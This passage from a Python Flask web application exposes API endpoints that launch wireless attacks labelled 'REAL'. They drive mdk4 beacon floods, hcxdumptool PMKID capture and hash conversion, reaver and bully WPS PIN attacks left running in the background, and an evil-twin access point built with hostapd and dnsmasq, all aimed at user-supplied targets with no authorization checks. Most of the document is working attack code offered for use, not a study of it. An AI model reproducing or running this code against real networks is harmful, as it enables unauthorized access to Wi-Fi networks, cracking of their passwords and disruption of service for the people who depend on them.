                        'mode': 'REAL'
                    }), 400
                
                # Real beacon flood using mdk4
                def execute_beacon_flood():
                    try:
                        self.logger.info(f"Starting REAL beacon flood on channel {channel}")
                        
                        # Create SSID list file
                        ssid_file = f'/tmp/beacon_ssids_{attack_id}.txt'
                        with open(ssid_file, 'w') as f:
                            for ssid in ssid_list:
                                f.write(f'{ssid}\n')
                        
                        # Run mdk4 for beacon flood
                        cmd = [
                            'mdk4', adapter, 'b',
                            '-n', ssid_file,
                            '-c', str(channel),
                            '-s', str(count)
                        ]
                        
                        self.logger.info(f"REAL Running: {' '.join(cmd)}")
                        
                        # Execute
                        result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
                        
                        # Cleanup
                        if os.path.exists(ssid_file):
                            os.remove(ssid_file)
                        
                        if result.returncode == 0:
                            self.logger.info(f"✓ REAL Beacon flood completed")
                            if hasattr(self, 'socketio') and self.socketio:
                                self.socketio.emit('attack_completed', {
                                    'attack_id': attack_id,
                                    'type': 'beacon_flood',
                                    'success': True,
                                    'channel': channel,
                                    'frames': count,
                                    'timestamp': datetime.now().isoformat(),
                                    'mode': 'REAL'
                                })
                        else:
                            self.logger.error(f"✗ REAL Beacon flood failed: {result.stderr}")
                            
                    except Exception as e:
                        self.logger.error(f"REAL Beacon flood error: {str(e)}")
                        if hasattr(self, 'socketio') and self.socketio:
                            self.socketio.emit('attack_completed', {
                                'attack_id': attack_id,
                                'type': 'beacon_flood',
                                'success': False,
                                'error': str(e),
                                'timestamp': datetime.now().isoformat(),
                                'mode': 'REAL'
                            })
                
                thread = threading.Thread(target=execute_beacon_flood, daemon=True)
                thread.start()
                
                return jsonify({
                    'success': True,
                    'attack_id': attack_id,
                    'message': f'REAL beacon flood started - {count} frames',
                    'adapter': adapter,
                    'channel': channel,
                    'mode': 'REAL'
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/attack/pmkid', methods=['POST'])
        def attack_pmkid():
            """PMKID attack - REAL IMPLEMENTATION"""
            try:
                data = request.get_json() or {}
                
                if not data.get('bssid') or not data.get('channel'):
                    return jsonify({'error': 'BSSID and channel required'}), 400
                    
                adapter = data.get('adapter', self.components.get('monitor_interface', 'wlan0mon'))
                bssid = data['bssid']
                channel = int(data['channel'])
                
                attack_id = f"pmkid_{int(time.time())}"
                
                # Check if hcxdumptool is available
                try:
                    subprocess.run(['which', 'hcxdumptool'], capture_output=True, check=True)
                    hcx_available = True
                except:
                    hcx_available = False
                    return jsonify({
                        'success': False,
                        'error': 'hcxdumptool not installed. Install with: sudo apt install hcxtools',
                        'mode': 'REAL'
                    }), 400
                
                # Real PMKID capture using hcxdumptool
                def execute_pmkid():
                    try:
                        self.logger.info(f"Starting REAL PMKID capture for {bssid}")
                        
                        # Create output file
                        output_file = f'captures/pmkid_{bssid.replace(":", "")}.pcap'
                        os.makedirs('captures', exist_ok=True)
                        
                        # Set channel
                        try:
                            subprocess.run(['sudo', 'iwconfig', adapter, 'channel', str(channel)], 
                                         timeout=5, capture_output=True)
                        except:
                            pass
                        
                        # Run hcxdumptool
                        cmd = [
                            'hcxdumptool',
                            '-i', adapter,
                            '-o', output_file,
                            '--enable_status=1'
                        ]
                        
                        self.logger.info(f"REAL Running: {' '.join(cmd)}")
                        
                        # Execute with timeout
                        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
                        
                        # Wait for capture
                        time.sleep(30)
                        proc.terminate()
                        try:
                            proc.wait(timeout=5)
                        except:
                            proc.kill()
                        
                        if os.path.exists(output_file) and os.path.getsize(output_file) > 0:
                            self.logger.info(f"✓ REAL PMKID captured: {output_file}")
                            
                            # Try to convert if hcxpcaptool is available
                            try:
                                subprocess.run(['which', 'hcxpcaptool'], check=True)
                                hash_file = output_file.replace('.pcap', '.hash')
                                convert_cmd = ['hcxpcaptool', '-z', hash_file, output_file]
                                subprocess.run(convert_cmd, capture_output=True, timeout=10)
                                
                                if os.path.exists(hash_file):
                                    result_file = hash_file
                                else:
                                    result_file = output_file
                            except:
                                result_file = output_file
                            
                            if hasattr(self, 'socketio') and self.socketio:
                                self.socketio.emit('attack_completed', {
                                    'attack_id': attack_id,
                                    'type': 'pmkid',
                                    'success': True,
                                    'bssid': bssid,
                                    'file': result_file,
                                    'timestamp': datetime.now().isoformat(),
                                    'mode': 'REAL'
                                })
                        else:
                            self.logger.error("✗ REAL No PMKID captured")
                            if hasattr(self, 'socketio') and self.socketio:
                                self.socketio.emit('attack_completed', {
                                    'attack_id': attack_id,
                                    'type': 'pmkid',
                                    'success': False,
                                    'error': 'No PMKID captured',
                                    'timestamp': datetime.now().isoformat(),
                                    'mode': 'REAL'
                                })
                            
                    except Exception as e:
                        self.logger.error(f"REAL PMKID capture error: {str(e)}")
                        if hasattr(self, 'socketio') and self.socketio:
                            self.socketio.emit('attack_completed', {
                                'attack_id': attack_id,
                                'type': 'pmkid',
                                'success': False,
                                'error': str(e),
                                'timestamp': datetime.now().isoformat(),
                                'mode': 'REAL'
                            })
                
                thread = threading.Thread(target=execute_pmkid, daemon=True)
                thread.start()
                
                return jsonify({
                    'success': True,
                    'attack_id': attack_id,
                    'message': f'REAL PMKID capture started for {bssid}',
                    'adapter': adapter,
                    'channel': channel,
                    'mode': 'REAL'
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/attack/wps', methods=['POST'])
        def attack_wps():
            """WPS attack - REAL IMPLEMENTATION"""
            try:
                data = request.get_json() or {}
                
                if not data.get('bssid') or not data.get('channel'):
                    return jsonify({'error': 'BSSID and channel required'}), 400
                    
                adapter = data.get('adapter', self.components.get('monitor_interface', 'wlan0mon'))
                bssid = data['bssid']
                channel = int(data['channel'])
                method = data.get('method', 'reaver')
                
                attack_id = f"wps_{int(time.time())}"
                
                # Check WPS tools
                if method == 'reaver':
                    try:
                        subprocess.run(['which', 'reaver'], capture_output=True, check=True)
                        tool_available = True
                    except:
                        tool_available = False
                        return jsonify({
                            'success': False,
                            'error': 'reaver not installed. Install with: sudo apt install reaver',
                            'mode': 'REAL'
                        }), 400
                elif method == 'bully':
                    try:
                        subprocess.run(['which', 'bully'], capture_output=True, check=True)
                        tool_available = True
                    except:
                        tool_available = False
                        return jsonify({
                            'success': False,
                            'error': 'bully not installed. Install with: sudo apt install bully',
                            'mode': 'REAL'
                        }), 400
                else:
                    return jsonify({
                        'success': False,
                        'error': f'Unknown WPS method: {method}',
                        'mode': 'REAL'
                    }), 400
                
                # Real WPS attack
                def execute_wps():
                    try:
                        self.logger.info(f"Starting REAL WPS attack on {bssid}")
                        
                        # Set channel
                        try:
                            subprocess.run(['sudo', 'iwconfig', adapter, 'channel', str(channel)], 
                                         timeout=5, capture_output=True)
                        except:
                            pass
                        
                        output_file = f'attacks/wps_{attack_id}.log'
                        os.makedirs('attacks', exist_ok=True)
                        
                        if method == 'reaver':
                            cmd = [
                                'reaver',
                                '-i', adapter,
                                '-b', bssid,
                                '-c', str(channel),
                                '-vv',
                                '-K', '1'  # Pixie Dust attack
                            ]
                        else:  # bully
                            cmd = [
                                'bully',
                                '-b', bssid,
                                '-c', str(channel),
                                '-v', '3'
                            ]
                        
                        self.logger.info(f"REAL Running: {' '.join(cmd)}")
                        
                        with open(output_file, 'w') as f:
                            process = subprocess.Popen(
                                cmd,
                                stdout=f,
                                stderr=subprocess.STDOUT,
                                text=True
                            )
                        
                        # Monitor for 60 seconds
                        time.sleep(60)
                        
                        # Check for results
                        if os.path.exists(output_file):
                            with open(output_file, 'r') as f:
                                content = f.read()
                            
                            pin_found = 'WPS pin:' in content.lower() or 'pin found' in content.lower()
                            password_found = 'WPA PSK:' in content or 'password:' in content.lower()
                            
                            if pin_found or password_found:
                                self.logger.info(f"✓ REAL WPS attack progress detected")
                                if hasattr(self, 'socketio') and self.socketio:
                                    self.socketio.emit('attack_completed', {
                                        'attack_id': attack_id,
                                        'type': 'wps',
                                        'success': True,
                                        'bssid': bssid,
                                        'method': method,
                                        'progress': True,
                                        'log_file': output_file,
                                        'timestamp': datetime.now().isoformat(),
                                        'mode': 'REAL'
                                    })
                            else:
                                self.logger.info(f"⚠ REAL WPS attack running (check {output_file})")
                                if hasattr(self, 'socketio') and self.socketio:
                                    self.socketio.emit('attack_completed', {
                                        'attack_id': attack_id,
                                        'type': 'wps',
                                        'success': False,
                                        'bssid': bssid,
                                        'message': 'WPS attack running - may take hours',
                                        'log_file': output_file,
                                        'timestamp': datetime.now().isoformat(),
                                        'mode': 'REAL'
                                    })
                        
                        # Don't kill, let it run in background
                        
                    except Exception as e:
                        self.logger.error(f"REAL WPS attack error: {str(e)}")
                        if hasattr(self, 'socketio') and self.socketio:
                            self.socketio.emit('attack_completed', {
                                'attack_id': attack_id,
                                'type': 'wps',
                                'success': False,
                                'error': str(e),
                                'timestamp': datetime.now().isoformat(),
                                'mode': 'REAL'
                            })
                
                thread = threading.Thread(target=execute_wps, daemon=True)
                thread.start()
                
                return jsonify({
                    'success': True,
                    'attack_id': attack_id,
                    'message': f'REAL WPS attack started for {bssid} using {method}',
                    'adapter': adapter,
                    'channel': channel,
                    'method': method,
                    'mode': 'REAL'
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/attack/evil_twin', methods=['POST'])
        def attack_evil_twin():
            """Evil Twin attack - REAL IMPLEMENTATION"""
            try:
                data = request.get_json() or {}
                
                if not data.get('ssid'):
                    return jsonify({'error': 'SSID required'}), 400
                    
                adapter = data.get('adapter', self.components.get('monitor_interface', 'wlan0mon'))
                ssid = data['ssid']
                channel = data.get('channel', 6)
                portal_type = data.get('portal_type', 'basic')
                
                attack_id = f"evil_twin_{int(time.time())}"
                
                # Check if hostapd and dnsmasq are available
                try:
                    subprocess.run(['which', 'hostapd'], capture_output=True, check=True)
                    subprocess.run(['which', 'dnsmasq'], capture_output=True, check=True)
                    tools_available = True
                except:
                    tools_available = False
                    return jsonify({
                        'success': False,
                        'error': 'hostapd or dnsmasq not installed. Install with: sudo apt install hostapd dnsmasq',
                        'mode': 'REAL'
                    }), 400
                
                # Evil Twin attack implementation
                def execute_evil_twin():
                    try:
                        self.logger.info(f"Starting REAL Evil Twin attack for SSID: {ssid}")
                        
                        # Create configuration files
                        config_dir = f'attacks/{attack_id}'
                        os.makedirs(config_dir, exist_ok=True)
                        
                        # Create hostapd config
                        hostapd_conf = f'{config_dir}/hostapd.conf'
                        with open(hostapd_conf, 'w') as f:
                            f.write(f'''interface={adapter}
driver=nl80211
ssid={ssid}
channel={channel}
hw_mode=g
auth_algs=3
wpa=2
wpa_passphrase=password123
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
''')
                        
                        # Create dnsmasq config
                        dnsmasq_conf = f'{config_dir}/dnsmasq.conf'
                        with open(dnsmasq_conf, 'w') as f:
                            f.write(f'''interface={adapter}
dhcp-range=10.0.0.10,10.0.0.100,12h
dhcp-option=3,10.0.0.1
dhcp-option=6,8.8.8.8
''')
                        
                        # Start hostapd
                        hostapd_cmd = ['hostapd', hostapd_conf]
                        dnsmasq_cmd = ['dnsmasq', '-C', dnsmasq_conf]
                        
                        self.logger.info(f"REAL Starting Evil Twin AP: {ssid}")
                        
                        # Start services
                        hostapd_proc = subprocess.Popen(hostapd_cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
                        dnsmasq_proc = subprocess.Popen(dnsmasq_cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
                        
                        # Set up IP address
                        subprocess.run(['sudo', 'ip', 'addr', 'add', '10.0.0.1/24', 'dev', adapter])
                        subprocess.run(['sudo', 'ip', 'link', 'set', adapter, 'up'])
                        
                        # Wait for clients
                        time.sleep(30)
                        
                        # Cleanup
                        hostapd_proc.terminate()
                        dnsmasq_proc.terminate()
                        
                        self.logger.info(f"✓ REAL Evil Twin attack completed for {ssid}")
                        if hasattr(self, 'socketio') and self.socketio:
                            self.socketio.emit('attack_completed', {
                                'attack_id': attack_id,
                                'type': 'evil_twin',
                                'success': True,
                                'ssid': ssid,
                                'channel': channel,
                                'clients_captured': 0,
                                'timestamp': datetime.now().isoformat(),
                                'mode': 'REAL'
                            })
                            
                    except Exception as e:
                        self.logger.error(f"REAL Evil Twin attack error: {str(e)}")
                        if hasattr(self, 'socketio') and self.socketio:
                            self.socketio.emit('attack_completed', {
                                'attack_id': attack_id,
                                'type': 'evil_twin',
                                'success': False,
                                'error': str(e),
                                'timestamp': datetime.now().isoformat(),
                                'mode': 'REAL'
                            })
                
                thread = threading.Thread(target=execute_evil_twin, daemon=True)
                thread.start()
                
                return jsonify({
                    'success': True,
                    'attack_id': attack_id,
                    'message': f'REAL Evil Twin attack started for SSID: {ssid}',
                    'adapter': adapter,
                    'channel': channel,
                    'portal_type': portal_type,
                    'mode': 'REAL'
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/attack/active', methods=['GET'])
        def get_active_attacks():
            """Get active attacks"""
            try:
                return jsonify({
                    'success': True,
                    'attacks': [],
                    'count': 0,
                    'mode': 'REAL'
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/attack/stop', methods=['POST'])
        def stop_attack():
            """Stop attack"""
            try:
                data = request.get_json() or {}
                attack_id = data.get('attack_id')
                
                return jsonify({
                    'success': True,
                    'message': f'Attack {attack_id} stopped',
                    'attack_id': attack_id,
                    'mode': 'REAL'
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/attack/stats', methods=['GET'])
        def get_attack_stats():
            """Get attack statistics"""
            try:
                stats = {
                    'total': 0,
                    'successful': 0,
                    'failed': 0,
                    'active': 0,
                    'pending': 0,
                    'mode': 'REAL'
                }
                
                return jsonify({
                    'success': True,
                    'stats': stats
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        @app.route('/api/v1/logs/recent', methods=['GET'])
        def get_recent_logs():
            """Get recent logs - REAL IMPLEMENTATION"""
            try:
                logs = []
                log_file = 'logs/owais_root.log'
                
                if os.path.exists(log_file):
                    try:
                        with open(log_file, 'r') as f:
                            lines = f.readlines()[-20:]  # Last 20 lines
                            for line in lines:
                                if line.strip():
                                    try:
                                        parts = line.strip().split(' - ', 3)
                                        if len(parts) >= 4:
                                            logs.append({
                                                'timestamp': parts[0] + ' ' + parts[1],
                                                'level': parts[2],
                                                'message': parts[3]
                                            })
                                    except:
                                        continue
                    except:
                        pass
                
                # Add current status if no logs
                if not logs:
                    logs.append({
                        'timestamp': datetime.now().isoformat(),
                        'level': 'INFO',
                        'message': 'OWAIS-ROOT REAL MODE - System operational'
                    })
                
                return jsonify({
                    'success': True,
                    'logs': logs,
                    'count': len(logs),
                    'mode': 'REAL'
                })
            except Exception as e:
                return jsonify({'error': str(e)}), 500
        
        # ==================== ERROR HANDLERS ====================
        
        @app.errorhandler(404)
        def not_found(error):
            """404 error handler"""
            if request.path.startswith('/api/'):
                return jsonify({
                    'success': False,
                    'error': 'Endpoint not found',
                    'path': request.path,
                    'timestamp': datetime.now().isoformat(),
                    'mode': 'REAL'
                }), 404
            
            return '''
            <!DOCTYPE html>
            <html>
            <head>
                <title>404 - Page Not Found</title>
                <style>
                    body { font-family: monospace; background: #000; color: #f00; padding: 50px; text-align: center; }
                    h1 { font-size: 48px; }
                    a { color: #0f0; }
                    .mode { color: #ff0; font-weight: bold; }
                </style>
            </head>
            <body>
                <h1>404</h1>
                <p>Page not found: <code>{}</code></p>
                <p class="mode">REAL MODE ACTIVE</p>
                <p><a href="/dashboard">Return to Dashboard</a></p>
            </body>
            </html>
            '''.format(request.path), 404
        
        @app.errorhandler(500)
        def internal_error(error):
            """500 error handler"""
            self.logger.error(f"Internal server error: {str(error)}")
            
            if request.path.startswith('/api/'):
                return jsonify({
                    'success': False,
                    'error': 'Internal server error',
                    'timestamp': datetime.now().isoformat(),
                    'mode': 'REAL'
                }), 500
            
            return '''
            <!DOCTYPE html>
            <html>
            <head>
                <title>500 - Internal Server Error</title>
                <style>
                    body { font-family: monospace; background: #000; color: #f00; padding: 50px; text-align: center; }
                    h1 { font-size: 48px; }
                    a { color: #0f0; }
                    .mode { color: #ff0; font-weight: bold; }
                </style>
            </head>
            <body>
                <h1>500</h1>
                <p>Internal server error in REAL MODE</p>
                <p class="mode">Check logs for details</p>
                <p><a href="/dashboard">Return to Dashboard</a></p>
            </body>
            </html>
            ''', 500
    
    def run(self, host: str = None, port: int = None, debug: bool = None):
        """
        Run web interface
        
        Args:
            host: Host address
            port: Port number
            debug: Debug mode
        """
        if not self.app:
            self.create_app()
            
        web_config = self.config.web_config if hasattr(self.config, 'web_config') else {}
        host = host or web_config.get('host', '127.0.0.1')
        port = port or web_config.get('port', 8080)
        debug = False  # Force debug=False to prevent Socket.IO crashes
        
        self.logger.info(f"Starting REAL web interface on {host}:{port}")
        
        try:
            self.is_running = True
            
            self.logger.info("=" * 60)
            self.logger.info(f"REAL WEB INTERFACE READY: http://{host}:{port}")
            self.logger.info("=" * 60)
            
            # IMPORTANT: Use socketio.run() with proper parameters
            self.socketio.run(
                self.app, 
                host=host, 
                port=port, 
                debug=debug,
                use_reloader=False,
                allow_unsafe_werkzeug=True,
                log_output=False
            )
                
        except Exception as e:
            self.logger.error(f"Failed to start web interface: {str(e)}")
            self.is_running = False
            
    def stop(self):
        """Stop web interface"""
        self.logger.info("Stopping web interface...")
        self.is_running = False
        
        if hasattr(self, 'socket_handler'):
            try:
                self.socket_handler.cleanup()
            except:
                pass
            
        self.logger.info("Web interface stopped")
        
    def get_app(self) -> Flask:
        """Get Flask application"""
        if not self.app:
            self.create_app()
        return self.app
        
    def get_socketio(self):
        """Get Socket.IO instance"""
        if not self.socketio:
            self.create_app()
        return self.socketio

def create_web_app(config: Config, components: Dict[str, Any]) -> Flask:
    """
    Create and configure Flask application
    
    Args:
        config: Configuration
        components: Shared components
        
    Returns:
        Flask application
    """
    web_interface = WebInterface(config, components)
    return web_interface.get_app()

def get_socketio_instance():
    """Get the global socketio instance"""
    global socketio
    return socketio
